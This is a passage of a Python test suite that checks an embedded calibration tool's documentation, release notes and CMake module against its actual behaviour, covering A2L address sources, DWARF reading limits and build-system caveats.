            "A script that matched `duplicate-declaration` for a name asked for twice matches "
            "`elf-symbol-ambiguous` instead, at the same exit status."
        ) in flattened(UNRELEASED)

    def test_it_counts_the_checks_needing_every_component_as_the_registry_does(self) -> None:
        for word in project_wide_counts(UNRELEASED):
            assert NUMBER_WORDS[word.lower()] == len(project_wide_checks()), (
                f"the release note says {word} checks need every component of a project, and "
                f"{len(project_wide_checks())} do"
            )

    def test_it_counts_the_entries_the_review_of_the_whole_tool_wrote(self) -> None:
        entries = [line for line in UNRELEASED.splitlines() if line.startswith("* **")]
        found = sum(1 for entry in UNRELEASED.split("\n* **")[1:] if REVIEW_PHRASE in entry)
        stated = re.search(
            r"the (\w+) entries that follow are what that review found", flattened(UNRELEASED)
        )
        if stated is None:
            assert found == 0, (
                "entries say they answer the review, and the note does not count them"
            )
            return
        assert NUMBER_WORDS[stated.group(1)] == found, (
            f"the release note says {stated.group(1)} of its {len(entries)} entries come from "
            f"the review, and {found} of them say so"
        )

    def test_it_states_the_format_of_the_dictionary_it_ships(self) -> None:
        """Three entries tell a reader which format to expect; one bump makes all three wrong."""
        from ddd.ir import DICTIONARY_FORMAT

        stated = re.findall(
            r"(?:dictionary (?:is|stays)|still) format (\d+)", flattened(UNRELEASED)
        )
        assert {int(number) for number in stated} <= {DICTIONARY_FORMAT}, (
            f"the release note announces dictionary format {sorted(set(stated))}, and the "
            f"tool writes {DICTIONARY_FORMAT}"
        )

    def test_it_names_both_commands_that_import_pyelftools(self) -> None:
        """20:M12. The toolbox's entry said that every other command runs without importing
        pyelftools, beside the entry for ``ddd generate a2l --image``, which reads its image
        through the same reader. Held to the whole changelog rather than to the topmost section,
        since the entry stays in the section of the release that carries it."""
        said = flattened(CHANGELOG)
        assert (
            "every command but it and `ddd generate` given `--image` runs without importing it"
        ) in said
        assert "every other command runs without importing it" not in said


def exported_models() -> list[str]:
    """Every pydantic model ``ddd.models`` exports, by name and in the order it exports them."""
    import ddd.models

    return [
        name
        for name in ddd.models.__all__
        if isinstance(found := getattr(ddd.models, name), type) and issubclass(found, BaseModel)
    ]


class TestTheContractsPage:
    """ "The generated reference for every model" is held to the models there are.

    ``StringConversion`` was added to the union, to the loader, to the schemas and to the
    specification, and the page that promises the reference rendered the other three kinds and
    not it: a reader looking up what ``{"kind": "string"}`` is held to found the page that says
    it documents everything, and nothing on it. Nothing here counts the models by hand.
    """

    CONTRACTS = PAGES["docs/data_contracts.rst"]

    @pytest.mark.parametrize("name", exported_models())
    def test_every_exported_model_is_rendered(self, name: str) -> None:
        assert f"autopydantic_model:: ddd.models.{name}" in self.CONTRACTS, (
            f"ddd.models exports {name} and the contracts page does not render it; add "
            f"'.. autopydantic_model:: ddd.models.{name}' under the section it belongs to."
        )


class TestTheDictionaryPage:
    """The page shows the dictionary "exactly" as the dump writes it, so it is compared with one.

    Three format bumps added keys to every object and to the top level, and the excerpts
    stayed at the shape of format 4 while claiming to be exact.
    """

    def test_the_curve_is_shown_as_the_dump_writes_it(self) -> None:
        from ddd.cli import main

        stream = io.StringIO()
        with contextlib.redirect_stdout(stream):
            assert main(["dump", str(ROOT / "examples" / "demo" / "demo.ddd.json")]) == 0
        dumped = next(
            entry for entry in json.loads(stream.getvalue())["objects"] if entry["name"] == "CurveA"
        )
        shown = next(
            block
            for block in json_blocks("docs/data_dictionary.rst")
            if isinstance(block, dict) and block.get("name") == "CurveA" and "owner" in block
        )
        assert shown == dumped

    def test_the_top_level_of_the_schema_is_shown_as_it_is_published(self) -> None:
        """The dialect and the definitions are left out, and the prose is shortened."""
        shown = next(
            block
            for block in json_blocks("docs/data_dictionary.rst")
            if isinstance(block, dict) and "properties" in block and "$defs" not in block
        )
        expected = {key: value for key, value in published("dictionary").items() if key[0] != "$"}
        assert without_descriptions(shown) == without_descriptions(expected)


class TestTheArtefactsPage:
    """The page shows the head of the demo's a2l, which the demo writes with no address source,
    so the lines it shows under the generator's comment are the ones the file has."""

    def test_the_head_of_the_a2l_is_shown_as_it_is_written(self, tmp_path: Path) -> None:
        output = tmp_path / "gen"
        assert main(["generate", "a2l", str(DEMO), "-o", str(output)]) == EXIT_OK
        written = (output / "DemoDevice.a2l").read_text(encoding="utf-8").splitlines()
        page = PAGES["docs/generated_artefacts.rst"]
        shown = page.split("   /* DemoDevice.a2l - generated from 'DemoDevice'", 1)[1].splitlines()
        assert [line.strip() for line in shown[1:4]] == written[1:4]


def view_attributes(cls: type) -> list[str]:
    """What a template can read off a view: its fields, properties and public methods."""
    names = [field.name for field in dataclasses.fields(cls)]
    names += [name for name, value in vars(cls).items() if isinstance(value, property)]
    names += [
        name
        for name, value in vars(cls).items()
        if callable(value) and not name.startswith("_") and name not in names
    ]
    return sorted(names)


class TestTheTemplateReference:
    """The reference is what a project writes its own templates from, so it lists everything.

    ``model.structures`` reached the model a release ago and the page never mentioned it; a
    types header written from the page dropped every structure the definitions depend on.
    """

    TEMPLATES = PAGES["docs/templates.rst"]

    @pytest.mark.parametrize("name", view_attributes(CodeModel))
    def test_every_attribute_of_the_model_is_documented(self, name: str) -> None:
        assert f"``model.{name}" in self.TEMPLATES

    @pytest.mark.parametrize(
        "name",
        sorted({*view_attributes(ObjectView), *view_attributes(MemberView)}),
    )
    def test_every_attribute_of_a_view_is_documented(self, name: str) -> None:
        assert f"``.{name}" in self.TEMPLATES

    @pytest.mark.parametrize(
        ("path", "name"),
        [
            *(("conversion", name) for name in view_attributes(ConversionView)),
            *(("limits", name) for name in view_attributes(LimitsView)),
        ],
    )
    def test_every_attribute_of_the_scale_views_is_documented(self, path: str, name: str) -> None:
        assert f"``.{path}.{name}``" in self.TEMPLATES


class TestTheFivePagesTheImageReaches:
    """``--image`` reads the addresses out of a linked image, and the pages that name where an
    address comes from say so beside the map."""

    def test_the_acronyms_page_says_dwarf_is_read_and_the_address_comes_from_the_image(
        self,
    ) -> None:
        page = flattened(PAGES["docs/acronyms.rst"])
        assert "DDD does not read it" not in page
        assert "``ddd generate a2l --image`` reads it to place the addresses the a2l needs" in page
        assert (
            "It is ``0x00000000`` until the linked image (``--image``) or an address map "
            "supplies the real one."
        ) in page
        assert "even when neither an image nor an address map was given" in page

    def test_the_faq_says_a_missing_address_is_warned_and_not_silent(self) -> None:
        page = flattened(PAGES["docs/faq.rst"])
        assert "keeps address zero silently" not in page
        assert (
            "Zero is the placeholder DDD writes when a symbol is not placed by the image "
            "(``--image``) or in the address map, and it is what the whole file gets when "
            "neither is given at all"
        ) in page
        assert (
            "A symbol the map does not mention keeps address zero and is named once in the "
            "``address-missing`` warning"
        ) in page

    def test_the_getting_started_page_offers_the_image_beside_the_map(self) -> None:
        page = flattened(PAGES["docs/getting_started.rst"])
        assert (
            "``ddd generate a2l --image firmware.elf`` reads the real addresses out of the "
            "linked image's debug information"
        ) in page

    def test_the_types_page_names_the_image_as_the_source_of_member_offsets(self) -> None:
        page = flattened(PAGES["docs/file_formats/types.rst"])
        assert (
            "``--image`` reads the answer out of the linked image's debug information, member "
            "offsets included"
        ) in page


class TestWhatThePagesSayOfSymbolLink:
    """``SYMBOL_LINK`` names a linker symbol and the offset from it. With ``--image`` a member's
    names its variable and its offset; before the link, and with a map, it names the path at
    offset 0, which no linker map can answer, and a tool reading the debug information may
    resolve it, which nobody tried (finding 1:I9)."""

    BEFORE = (
        "Before the link, and with an address map, which gives a symbol's address and nothing "
        "of a member's offset, the record names the member's path at offset 0, which is a path "
        "no linker map can answer."
    )
    UNTRIED = (
        "A tool that reads the debug information of the linked image may resolve it; no such "
        "tool was tried."
    )

    def test_the_specification_says_what_an_image_and_what_a_map_gives_a_member(self) -> None:
        spec = flattened(SPEC)
        assert (
            "`SYMBOL_LINK` names the linker symbol and the offset from it, as ASAP2 defines the "
            "record: with `--image`, `Inlet.cells[1].v` carries the variable's own symbol, "
            "`Inlet`, and the member's offset from that symbol's address in bytes, both taken "
            "from where the image placed the member."
        ) in spec
        assert (
            "Before the link, and with an address map, which gives a symbol's address and "
            "nothing of a member's offset, the record of a member names its path at offset 0, "
            "and that is a path no linker map can answer."
        ) in spec
        assert self.UNTRIED in spec
        assert "the `SYMBOL_LINK` symbol and the key of the address map" not in spec

    def test_the_concept_page_says_it(self) -> None:
        page = flattened(PAGES["docs/concept.rst"])
        assert (
            "With ``--image`` its record names the variable's symbol and the member's offset "
            "from it, both taken from where the image placed the member"
        ) in page
        assert self.BEFORE in page
        assert self.UNTRIED in page

    def test_the_faq_says_a_map_based_patcher_needs_the_image_run_for_a_member(self) -> None:
        page = flattened(PAGES["docs/faq.rst"])
        assert (
            "for a member only once the a2l was written with ``--image``, where the record "
            "names the variable's symbol and the member's offset from it; before the link the "
            "record of a member names a path no linker map can answer."
        ) in page

    def test_the_types_and_artefacts_pages_say_it(self) -> None:
        types = flattened(PAGES["docs/file_formats/types.rst"])
        assert (
            "the member's path at offset ``0``, which names no symbol a linker map holds. With "
            "``--image`` it names the variable's own symbol, ``Inlet``, and the member's offset "
            "from it in bytes"
        ) in types
        assert "The offset in ``SYMBOL_LINK`` is ``0`` and means it" not in types
        page = flattened(PAGES["docs/generated_artefacts.rst"])
        assert (
            "a structure member names the variable and its own offset when ``--image`` placed "
            "it, and its path at offset 0 before the link or with a map, which is a path no "
            "linker map can answer."
        ) in page


class TestWhatThePagesSayTheImageIsHeldTo:
    """``elf-mismatch`` holds the definition on every image and a consumer's declaration where the
    compiler records it, which clang does not for an extern a unit only reads. The four pages that
    describe the run say so, since a page that promised the header half everywhere would be the
    claim the check exists to retire (finding 1:I12)."""

    CLAUSE = "which gcc does for a variable a unit reads and clang does not"

    def test_the_concept_page_holds_the_definition_everywhere_and_the_header_where_recorded(
        self,
    ) -> None:
        page = flattened(PAGES["docs/concept.rst"])
        assert (
            "it holds the definition of each variable it places - size, encoding, qualifiers "
            "and shape - to the declaration, on every image, and a consumer's ``extern`` to "
            "the qualifiers of its kind where the compiler records it in the debug "
            f"information, {self.CLAUSE}."
        ) in page
        assert "so a template that drops a ``const`` or ``volatile`` the kind carries" not in page

    def test_the_build_page_says_a_header_is_caught_on_a_gcc_image_and_not_a_clang_one(
        self,
    ) -> None:
        page = flattened(PAGES["docs/build_integration.rst"])
        assert "The definition is held on every image" in page
        assert (
            "A consumer's declaration is held to the qualifiers of its kind where the compiler "
            f"records it in the debug information, {self.CLAUSE}, so a component header that "
            "leaves out ``volatile`` is caught on a gcc image and not on a clang one."
        ) in page
        assert "are caught here, in the c that was compiled" not in page

    def test_the_specification_and_the_artefacts_page_name_the_declaration_half(self) -> None:
        spec = flattened(SPEC)
        assert (
            "A unit's declaration of a variable it does not define, a consumer's `extern`, is "
            "held to the qualifiers of its kind the same way where the image's debug "
            "information records it, which gcc's does for a variable a unit reads and "
            "clang's does not."
        ) in spec
        page = flattened(PAGES["docs/generated_artefacts.rst"])
        assert (
            "A consumer's ``extern`` that leaves out a qualifier of its kind is a warning too, "
            "where the compiler records the declaration in the debug information, "
            f"{self.CLAUSE}."
        ) in page


class TestWhereConstVolatileLiesAndWhatAGarbageCollectingLinkDrops:
    """What the pages say of the placement of a ``const volatile`` object, which the committed
    images measure (``test_a_const_volatile_object_lies_...``), and of ``--gc-sections``, which
    the example template's ``DDD_RETAIN`` answers (``TestRetainingADefinition...``)."""

    PLACEMENT = ("SPEC.md", "docs/generated_artefacts.rst")
    BRIEF = (
        "docs/concept.rst",
        "docs/getting_started.rst",
        "docs/file_formats/variable_definition.rst",
    )
    GONE = (
        "target independent",
        "out of the read only category",
        "becomes a plain",
        "every byte of it crossing",
        "-A ddd_globals.o",
        "when they are ``const volatile``",
        "leaves ``.rodata`` for ``.data``",
        "out of ``.rodata`` into",
        "stops putting the object in",
        "out of read only memory",
        "should** be confirmed",
        "measured with gcc 12.2.0 on ddd's own generated demo",
        "The definitions reach the image whole",
        "What that costs is not a write that fails",
        "prints, identically at",
    )

    @staticmethod
    def page(name: str) -> tuple[str, str]:
        """The page flattened and lower cased, and the quote its markup writes code in."""
        text = SPEC if name == "SPEC.md" else PAGES[name]
        return flattened(text).lower(), "``" if name.endswith(".rst") else "`"

    @pytest.mark.parametrize("name", [*PLACEMENT, *BRIEF])
    def test_no_page_says_volatile_moves_an_object_out_of_read_only_data(self, name: str) -> None:
        text, _ = self.page(name)
        for gone in self.GONE:
            assert gone.lower() not in text

    @pytest.mark.parametrize("name", [*PLACEMENT, *BRIEF])
    def test_every_page_says_volatile_does_not_move_a_value_to_ram_on_a_toolchain_measured(
        self, name: str
    ) -> None:
        text, q = self.page(name)
        assert f"{q}volatile{q} does not move a value to ram on any toolchain measured" in text

    @pytest.mark.parametrize("name", PLACEMENT)
    def test_the_placement_is_said_with_the_versions_measured_and_what_a_tool_does(
        self, name: str
    ) -> None:
        text, q = self.page(name)
        for sentence in (
            "gcc 14.2.0 (x86_64, i686, aarch64, powerpc and s390x), arm-none-eabi-gcc 14.2.1 and "
            "clang 19.1.7",
            f"hold every {q}const volatile{q} object in {q}.rodata{q}, which is not writable, "
            f"except the small ones on powerpc, which lie in {q}.sdata{q}, a writable section, "
            f"as the plain {q}const{q} objects of their size do",
            "depends on the target and on the compiler's version, and no other version was "
            "measured",
            "is the project's to decide",
            "a tool writes a parameter that stays in flash through an overlay or an emulation "
            "memory",
        ):
            assert sentence.lower() in text

    def test_the_artefacts_page_says_what_the_hosted_program_and_nm_showed(self) -> None:
        text, q = self.page("docs/generated_artefacts.rst")
        for sentence in (
            "was run as a hosted program (gcc 15.2.0, binutils 2.46) that stores 7 through the "
            f"address of {q}Gain{q}",
            "on an ordinary hosted build the store faults, a segmentation fault, at "
            f"{q}-O0{q}, {q}-O2{q} and {q}-Os{q}, for {q}const{q} and {q}const volatile{q} alike, "
            f"because both lie in {q}.rodata{q}",
            f"a plain {q}const{q} object reads 3 and {q}apply(1){q} returns 3 at all three "
            f"levels, while memory holds 7 at {q}-O0{q} and still 3 at {q}-O2{q} and {q}-Os{q}",
            f"a {q}const volatile{q} object reads 7 and {q}apply(1){q} returns 7 at all three",
            "what a particular target does with a store to flash is the target's to say, and "
            "was not measured",
            f"{q}nm{q} the class {q}R{q}, not {q}D{q}, on every image measured but the small "
            "objects of powerpc",
        ):
            assert sentence.lower() in text

    @pytest.mark.parametrize("name", BRIEF)
    def test_the_shorter_pages_say_the_placement_is_the_projects_and_depends_on_the_toolchain(
        self, name: str
    ) -> None:
        text, _ = self.page(name)
        assert "depends on the target and on the compiler's version" in text
        assert "the project's to decide" in text

    @pytest.mark.parametrize("name", ["SPEC.md", "docs/templates.rst"])
    def test_the_specification_and_the_templates_page_say_what_gc_sections_does_and_the_macro(
        self, name: str
    ) -> None:
        text, q = self.page(name)
        for sentence in (
            f"a link with {q}--gc-sections{q} drops a definition no code references",
            f"the a2l then carries its object at address 0 or, given the image with "
            f"{q}--image{q}, reports it {q}address-missing{q}",
            f"the example template {q}ddd_globals.c.jinja2{q} puts {q}DDD_RETAIN{q} before every "
            "definition, and it is empty unless the project defines it",
            f"on elf a project that links with {q}--gc-sections{q} defines it as "
            f"{q}__attribute__((used, retain)){q}, which with gcc 15.2.0, binutils 2.46 and "
            f"{q}-fdata-sections{q} kept every object of the demo where the empty macro kept "
            f"none, and {q}used{q} alone kept none",
            f"on pe gcc ignores {q}retain{q}, so the macro does not keep a definition there, and "
            "a reference to the object from code that is linked, or a linker script that keeps "
            "the section, does",
            "linking the demo this way gave the same result on this host with "
            f"{q}-fdata-sections{q} and without it",
        ):
            assert sentence.lower() in text


class TestWhatTheToolboxSaysOfDisagreementsAndCplusplus:
    """The sentences about what the toolbox refuses, reports and leaves to the author."""

    def pages(self) -> tuple[str, str]:
        return flattened(SPEC), flattened(PAGES["docs/toolbox.rst"]).replace("``", "`")

    def test_both_pages_state_that_the_reader_is_for_c_and_refuses_each_cplusplus_shape(
        self,
    ) -> None:
        spec, page = self.pages()
        for text in (spec, page):
            assert "a structure with a base class" in text
            assert "a structure with a static member" in text
            assert "namespace" in text
        assert (
            "reader is for the C that gcc and clang write, and C++ is refused rather than "
            "described wrongly"
        ) in spec
        assert "The reader is for the C that gcc and clang write, and C++ is not described" in page

    def test_both_pages_state_that_units_disagreeing_about_a_variable_are_reported(self) -> None:
        spec, page = self.pages()
        assert (
            "a common symbol declared at two sizes, an array of two lengths, a weak definition "
            "over a strong one of another type"
        ) in spec
        assert "the variable is `elf-type-conflict`, naming both, and is not described" in spec
        assert "a common symbol (`-fcommon`) declared at two sizes, an array declared with two" in (
            page
        )
        assert "The variable is left out, since no one of the descriptions is right" in page

    def test_both_pages_state_which_section_an_overlaid_address_belongs_to(self) -> None:
        spec, page = self.pages()
        assert "It is the section the variable's symbol names (`st_shndx`)" in spec
        assert "`elf-section-ambiguous`, since its section and its initial value cannot" in spec
        assert "the variable's section is the one its symbol names" in page
        assert "a variable that nothing places in either is `elf-section-ambiguous`" in page

    def test_both_pages_state_that_the_identity_is_the_author_s_to_state(self) -> None:
        spec, page = self.pages()
        assert "`--identity-conversions` writes the identity on every entry and member" in spec
        assert "is a `schema` error until its author states it" in spec
        assert "`--identity-conversions` writes the identity where you state it" in page
        assert "``Cal_Gain`` states no `conversion`, and that is deliberate" in page.replace(
            "`Cal_Gain` states", "``Cal_Gain`` states"
        )

    def test_the_largest_float32_is_said_to_be_written_as_the_double_it_is(self) -> None:
        spec, page = self.pages()
        assert "except FLT_MAX and its negative, which are written as the double each is" in spec
        assert "except FLT_MAX and its negative, written as the double each is" in page

    def test_the_pages_limit_the_static_member_refusal_to_where_dwarf_writes_it_as_a_member(
        self,
    ) -> None:
        spec, page = self.pages()
        for text in (spec, page):
            assert "at DWARF 5 gcc writes it apart" in text
            assert "described by its storage" in text

    def test_the_spec_lists_the_scoped_variable_among_the_reasons_image_places_nothing(
        self,
    ) -> None:
        spec, _ = self.pages()
        assert "a variable of a C++ namespace or class, which DDD does not read" in spec

    def test_a_name_two_arguments_reach_is_said_to_be_refused_naming_both(self) -> None:
        spec, page = self.pages()
        assert "naming both arguments, since DDD names an object once" in spec
        assert "are refused too, naming both arguments" in page


class TestWhatTheReaderAndTheToolboxSay:
    """The sentences about the reader's reach and the reasons a variable has no address."""

    def test_the_reader_does_not_claim_every_variation_of_dwarf(self) -> None:
        assert "Every variation of DWARF" not in ELF_SOURCE
        assert "an image it cannot read - type units, gcc's link-time optimisation" in ELF_SOURCE

    def test_the_spec_limits_the_atomic_refusal_to_what_the_debug_information_states(self) -> None:
        spec = flattened(SPEC)
        assert "or an `_Atomic` type where the debug information states it, is refused" in spec
        assert "writes `_Atomic uint32_t` as the plain type, which is then read as one" in spec

    def test_the_spec_and_the_page_state_the_two_messages_the_selection_gives(self) -> None:
        said = (
            "defined where the debug information does not describe it",
            "is `elf-no-storage` once, naming the units",
        )
        spec = flattened(SPEC)
        page = flattened(PAGES["docs/toolbox.rst"]).replace("``", "`")
        for sentence in said:
            assert sentence in spec
        assert "defined where the debug information does not describe it" in page
        assert "is reported once, naming the units, since a unit prefix would take none" in page

    def test_the_spec_and_the_page_tell_a_split_image_and_a_g1_variable_what_they_are(
        self,
    ) -> None:
        """``from-elf`` told a split image that its units had no ``-g`` and a ``-g1`` variable
        that it was ``void``, as the placement of ``--image`` no longer does."""
        spec = flattened(SPEC)
        page = flattened(PAGES["docs/toolbox.rst"]).replace("``", "`")
        assert (
            "or, where the image's debug information is split into `.dwo` files (`-gsplit-dwarf`), "
            "which the reader does not read, to be described there; and a variable `-g1` leaves "
            "without a type is `elf-type-unsupported`, in a sentence saying so"
        ) in spec
        assert (
            "or, in an image whose debug information is split into `.dwo` files (`-gsplit-dwarf`), "
            "is described in those, which the tool does not read"
        ) in page
        assert "and a variable the debug information gives no type, as `-g1` leaves every one" in (
            page
        )


class TestWhatThePagesSayOfAnObjectTheBuildLeftOut:
    """An object that states a condition is left out only where the build holds nothing of it,
    and that rule has to read the same wherever a reader meets it."""

    def test_the_specification_s_address_missing_is_not_for_unconditional_objects_alone(
        self,
    ) -> None:
        spec = flattened(SPEC)
        assert "an object the A2L carries, one that states no condition, gets no" not in spec
        assert (
            "An object that states a condition, and of which the build holds nothing, is not "
            "carried: the A2L leaves it out, as `condition-left-out` says. One the build holds, "
            "and the map or the image does not place, is `address-missing` whatever condition it "
            "states."
        ) in spec
        assert "uncovered, one that states no condition, is `address-missing`" not in spec
        assert (
            "is `address-missing` ([section 4](#4-consistency-checks)), an object that states a "
            "condition among them wherever the build holds anything of it, one it holds nothing "
            "of being left out as above"
        ) in spec

    def test_the_pages_say_what_goes_with_an_object_left_out_is_not_named_by_address_missing(
        self,
    ) -> None:
        """A measurement that asked to stay out of the a2l and was in it only as the input of an
        axis the run left out is not in the file, so no page may say it reaches it."""
        assert (
            "What the A2L leaves out with it is not carried either: a curve or a map over an "
            "axis left out, which `reference-left-out` names, and a measurement that asked to "
            "stay out of the A2L and was in it only as the input of such an axis, which no "
            "finding names."
        ) in flattened(SPEC)
        assert (
            "What the a2l leaves out with it is not reported here either: a curve or a map over "
            "an axis so left out, which ``reference-left-out`` names, and a measurement that "
            "asked to stay out of the file and was in it only as the input of such an axis, "
            "which no finding names."
        ) in flattened(CONSISTENCY_CHECKS)
        assert (
            "What the a2l leaves out with that object is not raised either: a curve or a map "
            "over an axis so left out, and a measurement that asked to stay out of the file and "
            "was in it only as the input of such an axis."
        ) in flattened(PAGES["docs/build_integration.rst"])

    def test_the_specification_says_when_a_linker_s_discard_reads_as_absence(self) -> None:
        """gold leaves a variable of a unit it discarded at an offset with no symbol, and GNU ld
        a tombstone address where it discards a section, both defects to show; GNU ld drops the
        debug information of a unit it discards whole, and nothing is left to read."""
        spec = flattened(SPEC)
        assert (
            "the linker discarded it and the image still shows so, at an address of 0 or all "
            "ones or at one no symbol of its name holds - is a defect"
        ) in spec
        assert (
            "A unit GNU ld discards whole loses its debug information too "
            "([section 6](#6-address-information)), so a variable of it reads as absent and is "
            "left out as one a condition compiled out is"
        ) in spec

    def test_the_specification_names_the_curve_that_goes_with_its_axis_at_warning(self) -> None:
        spec = flattened(SPEC)
        assert "over an axis so left out with it; `condition-left-out` says so at `info`" not in (
            spec
        )
        assert (
            "A curve or a map over an axis so left out goes with it, and since the build holds "
            "the curve or the map, `reference-left-out` names it at `warning`"
        ) in spec

    def test_the_build_page_and_the_check_reference_say_what_the_run_does(self) -> None:
        page = flattened(PAGES["docs/build_integration.rst"])
        assert "once, for the objects that state no condition" not in page
        assert (
            "raises it, once, for the objects it lacks, save a conditional one of which it names "
            "neither the object nor a member, which is left out of the a2l and reported at "
            "``info``: a structure the map names by its own name, as ``nm`` lists it, keeps its "
            "members ``address-missing``"
        ) in page
        reference = flattened(CONSISTENCY_CHECKS)
        assert "would name a record it does not have" not in reference
        assert (
            "leaves a curve or a map out with its axis (``reference-left-out``), and writes an "
            "axis whose input it left out with no input quantity"
        ) in reference

    def test_the_build_page_shows_what_its_example_prints_where_gcc_links_position_independent(
        self,
    ) -> None:
        """Run as the page says, the example's image is position independent on a Debian or
        Ubuntu host, and the step says so first."""
        page = PAGES["docs/build_integration.rst"]
        assert (
            "   firmware.elf: info[image-load-relative]: the image is position independent, so the "
            "addresses the a2l states are offsets from where it loads\n"
            "       note: a project that adds its load base when it reads the a2l is right, and "
            "one that does not finds every address wrong\n"
            "   firmware.elf: info[condition-left-out]: the image has no address for 'ValueG', "
            "which is only present in the build when 'defined(FEATURE_X)'; it is left out of the "
            "a2l\n"
            "       note: the image's debug information holds no variable named 'ValueG'\n"
            "   2 infos\n"
        ) in page
        flat = flattened(page)
        assert (
            "Built where gcc links position independent by default, as it does on a Debian or "
            "Ubuntu host, it prints:"
        ) in flat
        assert (
            "The first is ``image-load-relative``: a position independent image holds offsets "
            "from where it loads, which the a2l states as they are"
        ) in flat
        assert "as ``-no-pie`` links this one, prints the second alone" in flat


class TestTheBuildIntegrationPage:
    """The cmake module is what a build runs, so the page and the module are held together."""

    CMAKE_MODULE = (ROOT / "cmake" / "Ddd.cmake").read_text(encoding="utf-8")

    def test_the_component_target_holds_back_what_the_registry_says(self) -> None:
        """A hand-kept list of two checks silenced two of the nine; the flag derives them."""
        command = re.search(
            r"\$\{DDD_EXECUTABLE\} check \"\$\{description\}\"(.*?)\n", self.CMAKE_MODULE
        )
        assert command is not None, "the module no longer checks a component on its own"
        assert "--standalone" in command.group(1), command.group(1)
        assert "-W" not in command.group(1), "a check named by hand beside the derived flag"

    def parsed_options(self) -> set[str]:
        """Every keyword ``ddd_generate`` accepts, read off its ``cmake_parse_arguments``."""
        body = self.CMAKE_MODULE.split("function(ddd_generate image)", 1)[1]
        lists = re.search(
            r'cmake_parse_arguments\(PARSE_ARGV 1 arg\s+"([^"]*)"\s+"([^"]*)"\s+"([^"]*)"\)', body
        )
        assert lists is not None, "ddd_generate no longer parses its arguments in one place"
        return {name for group in lists.groups() for name in group.split(";") if name}

    def test_every_option_of_ddd_generate_has_a_row_on_the_page(self) -> None:
        """An option the module parses and the page does not list is one nobody finds."""
        rows = set(
            re.findall(r"^   \* - ``([A-Z0-9_]+)", PAGES["docs/build_integration.rst"], re.M)
        )
        assert self.parsed_options() <= rows, sorted(self.parsed_options() - rows)

    def test_every_target_ddd_generate_creates_has_a_row_on_the_page(self) -> None:
        """The module's header lists what the call creates, and the page's table is where a
        reader looks a target up: one listed in either alone is one somebody misses."""
        created = re.findall(r"^# \* (<stem>_ddd_\w+)", self.CMAKE_MODULE, re.M)
        rows = re.findall(
            r"^   \* - ``(<stem>_ddd_\w+)``", PAGES["docs/build_integration.rst"], re.M
        )
        assert created, "the module's header no longer lists the targets it creates"
        assert sorted(rows) == sorted(created)

    def test_the_generated_project_names_its_plugins(self) -> None:
        """The project the module writes has to carry what the call declared, plugins included."""
        template = re.search(
            r"file\(GENERATE\s+OUTPUT \"\$\{output\}\"\s+CONTENT \"(.*?)\"\)",
            self.CMAKE_MODULE,
            re.S,
        )
        assert template is not None, "the module no longer writes the project with file(GENERATE)"
        assert '\\"plugins\\"' in template.group(1), template.group(1)

    def test_the_schema_step_closes_over_the_plugins(self) -> None:
        step = re.search(r"schema all --output \"\$\{directory\}\"([^\n]*)", self.CMAKE_MODULE)
        assert step is not None, "the module no longer writes the schemas"
        assert "plugin" in step.group(1), step.group(0)

    def test_plugins_and_project_exclude_each_other(self) -> None:
        """Two lists of plugins would be two sources of truth; the module refuses the pair."""
        assert re.search(r"FATAL_ERROR \"ddd_generate: PLUGINS[^\"]*PROJECT", self.CMAKE_MODULE)

    def test_the_pages_say_when_a_plugins_file_reaches_a_component_compiling_it(self) -> None:
        """The module cannot declare a plugin's files, whose names the plugin chooses when it
        runs, so under Ninja a change of one reaches a component compiling it a build late,
        however that component is ordered after the generation: the page offered that ordering
        as what keeps the component right. It says what happens instead, under either generator,
        and what a project can do - depending on the dictionary, which a description change
        reaches and an edit of the plugin's code does not - and so does the specification."""
        page = flattened(PAGES["docs/build_integration.rst"])
        assert "so a target that consumes one depends on" not in page
        assert (
            "under Ninja that is not enough, a change of the file reaching a component compiling "
            "it a build late"
        ) in page
        assert (
            "under Ninja a change of one reaches a component compiling it a build late: ninja "
            "looked at the file before the generation rewrote it, however the component is "
            "ordered after the generation"
        ) in page
        assert (
            "a project making the component's object depend on the dictionary - "
            "``set_source_files_properties(<file> PROPERTIES OBJECT_DEPENDS <dictionary>)``, the "
            "path being the image's ``DDD_DICTIONARY`` property - has such a change reach the "
            "component in one build"
        ) in page
        assert (
            "An edit of the plugin's own code that changes only what it writes, and not its model, "
            "leaves the dictionary as it was, and reaches the component a build late all the "
            "same. Under a Makefile generator the build after "
            "either is right. A clean leaves a plugin's files"
        ) in page
        assert "A ``{component}`` header has no such rule, nor has a plugin's file" in page
        spec = flattened(SPEC)
        assert (
            "A plugin's files are declared by nothing, so under Ninja a change of one reaches a "
            "component compiling it a build late, however that component is ordered after the "
            "generation"
        ) in spec
        assert (
            "a component whose object depends on the dictionary - `OBJECT_DEPENDS` on the path of "
            "`DDD_DICTIONARY` - is compiled again in that build, while an edit of the plugin's own "
            "code that changes only what it writes, and not its model, leaves the dictionary as "
            "it was and still reaches it a build late"
        ) in spec

    def test_the_pages_say_a_renamed_component_reaches_its_readers_a_build_late(self) -> None:
        """A component renamed in its description, in the collected mode, has its header
        declared under the old name until the build is configured again: under Ninja the build
        after a change of the new header compiles its readers against the old one, which is
        what declaring the headers is for, and the pages said only that the generation runs at
        every build."""
        page = flattened(PAGES["docs/build_integration.rst"])
        assert (
            "so under Ninja the generation runs at every build for the header of the old one, "
            "which it no longer writes, and a change of the new one reaches the components "
            "reading it a build late"
        ) in page
        assert (
            "until which, under Ninja, the generation runs at every build and a change of that "
            "component's header reaches its readers a build late"
        ) in flattened(SPEC)

    def test_the_page_says_an_lto_image_cannot_be_read_by_the_image_step(self) -> None:
        """The tool refuses an image gcc linked with ``-flto``, and the page leading with
        ``ADDRESSES_FROM_IMAGE`` says so in the words of the refusal, and what to do."""
        page = flattened(PAGES["docs/build_integration.rst"])
        refusal = (
            "its DWARF comes from gcc's link-time optimisation, which this tool does not read; "
            "build it without -flto"
        )
        assert refusal in ELF_SOURCE.replace('"\n            f"', "")
        assert f'exit 2, with "{refusal}"' in page
        assert (
            "A project that links with ``-flto`` and keeps it takes its addresses from a map "
            "instead (``ADDRESS_MAP``, below)"
        ) in page
        assert "built with ``-g`` and without ``-flto``" in page

    def test_the_example_is_shown_as_shipped_without_its_comments(self) -> None:
        """The page calls its block the shipped file minus comments, so that is what it is."""
        shipped = (ROOT / "examples" / "cmake" / "CMakeLists.txt").read_text(encoding="utf-8")
        expected = [line for line in shipped.splitlines() if not line.lstrip().startswith("#")]
        page = PAGES["docs/build_integration.rst"]
        block = re.search(
            r"with its\ncomments removed[^\n]*\n\n\.\. code-block:: cmake\n\n((?:   .*\n|\n)+)",
